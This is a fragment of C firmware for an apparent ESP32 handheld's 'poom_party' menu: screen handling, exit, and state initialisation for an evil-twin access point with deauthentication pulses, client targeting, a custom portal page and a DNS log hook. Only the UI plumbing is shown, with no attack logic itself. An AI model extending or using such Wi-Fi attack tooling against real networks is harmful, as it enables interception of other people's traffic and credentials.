                if (s_sweep_mode) { s_sweep_idx = 0U; s_client_sel = 0U; s_sweep_mark_ms = pp_now_ms_(); }
                pp_evil_start_targeted_();
                s_screen = PP_SCREEN_EVIL_RUN;
            }
            else if (b.button == BTN_B)
                s_screen = s_evil_broad ? PP_SCREEN_EVIL_ALL : PP_SCREEN_EVIL_CLIENTS;
            break;

        case PP_SCREEN_EVIL_RUN:
        case PP_SCREEN_EVIL_GUARD:
            if (b.button == BTN_B)
            {
                pp_evil_stop_();
                s_guard = false;
                s_screen = s_evil_broad ? PP_SCREEN_EVIL_ALL : PP_SCREEN_EVIL_SCAN;
            }
            break;

        default:
            break;
    }
}

/* ========================================================================== */
/*  Lifecycle                                                                 */
/* ========================================================================== */
static void pp_exit_(void)
{
    TaskHandle_t current = xTaskGetCurrentTaskHandle();

    s_active = false;
    s_exit_requested = false;

    if (s_role == PP_ROLE_TWIN) pp_twin_stop_();
    if (s_role == PP_ROLE_EVIL) pp_evil_stop_();
    pp_link_stop_();
    s_role = PP_ROLE_NONE;
    s_paired = false;
    s_link_up = false;

    if (s_task != NULL)
    {
        if (s_task != current) { TaskHandle_t t = s_task; s_task = NULL; vTaskDelete(t); }
        else { s_task = NULL; }
    }

    if (s_buttons_subscribed)
    {
        (void)poom_sbus_unsubscribe_cb(PP_BUTTON_TOPIC, pp_button_cb_, (void *)PP_SBUS_USER);
        s_buttons_subscribed = false;
    }

    const uint8_t token = 1;
    (void)poom_sbus_publish(POOM_MENU_RESUME_TOPIC, &token, sizeof(token), 0);
}

void menu_poom_party_init(void)
{
    s_active = true;
    s_exit_requested = false;
    s_screen = PP_SCREEN_CONFIRM;
    s_role = PP_ROLE_NONE;
    s_role_sel = 0U;
    s_paired = false;
    s_link_up = false;
    memset(s_partner_mac, 0, sizeof(s_partner_mac));
    s_op_channel = PP_CONTROL_CHANNEL;
    s_ap_count = 0U; s_ap_sel = 0U; s_ap_scroll = 0U;
    s_target_ap_valid = false;
    s_client_count = 0U; s_client_sel = 0U;
    s_all_count = 0U; s_all_sel = 0U; s_all_scroll = 0U;
    s_show_mac = false; s_evil_broad = false;
    s_caught_count = 0U;
    s_sweep_mode = false; s_sweep_cycle = 0U; s_sweep_idx = 0U;
    s_evil_running = false; s_guard = false; s_deauth_pulses = 0U;
    s_renudge_req = false; s_evil_target_caught = false; s_evil_resume_req = false;
    s_twin_ssid[0] = '\0'; s_twin_target_acquired = false;
    s_twin_have_client = false; s_passthrough = false; s_passthrough_tried = false;
    s_twin_custom_page = false;
    s_twin_from_evil_valid = false; s_twin_got_target = false; s_twin_target_present = false;
    memset(s_twin_from_evil, 0, sizeof(s_twin_from_evil));
    s_uplink_count = 0U; s_uplink_sel = 0U; s_uplink_scroll = 0U;
    s_uplink_connecting = false; s_uplink_mark_ms = 0U; s_uplink_ssid[0] = '\0';
    s_scanning = false; s_scan_ch = 0U; s_scan_pass = 0U;
    s_dns_feed_count = 0U; s_dns_total = 0U;
    s_banner[0] = '\0';

    /* pp_dns_record_() is the hook an on-device DNS tap calls to feed the UI +
     * SD log (see docs/poom_party.md). Reference it so it stays linked until
     * that tap is wired, without a dead-code warning. */
    (void)&pp_dns_record_;

    if (!s_buttons_subscribed)
    {
        if (poom_sbus_subscribe_cb(PP_BUTTON_TOPIC, pp_button_cb_, (void *)PP_SBUS_USER))
        {
            s_buttons_subscribed = true;
        }
        else
        {
            s_active = false;
            const uint8_t token = 1;
            (void)poom_sbus_publish(POOM_MENU_RESUME_TOPIC, &token, sizeof(token), 0);
            return;
        }
    }

    if (s_task == NULL)
    {
        (void)xTaskCreate(pp_task_, "poom_party", PP_STACK, NULL, PP_PRIO, &s_task);
    }
}
